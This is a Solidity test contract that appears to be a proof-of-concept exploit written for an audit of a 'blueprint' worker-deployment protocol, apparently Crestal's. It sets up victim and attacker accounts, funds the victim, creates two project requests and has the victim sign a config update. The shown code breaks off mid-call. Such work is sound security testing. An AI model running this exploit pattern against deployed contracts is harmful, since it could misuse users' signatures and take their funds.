// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_391_L03_r1 is ExhibitHarness {
    uint256 internal constant VICTIM_PK = 0xA11CE;
    uint256 internal constant COST = 100e18;
    string internal constant URL = "app.crestal.network";
    string internal constant UPDATED = "updatedConfig";

    address internal victim;
    address internal attacker;
    bytes32 internal projectA;
    bytes32 internal projectB;
    bytes32 internal requestA;
    bytes32 internal requestB;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xB0B);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayments();
        _fundVictim();
        _createRequests();
        _workerProofOnB();

        bytes memory sig = _signUpdate(projectA, UPDATED);
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectA, requestA, UPDATED, sig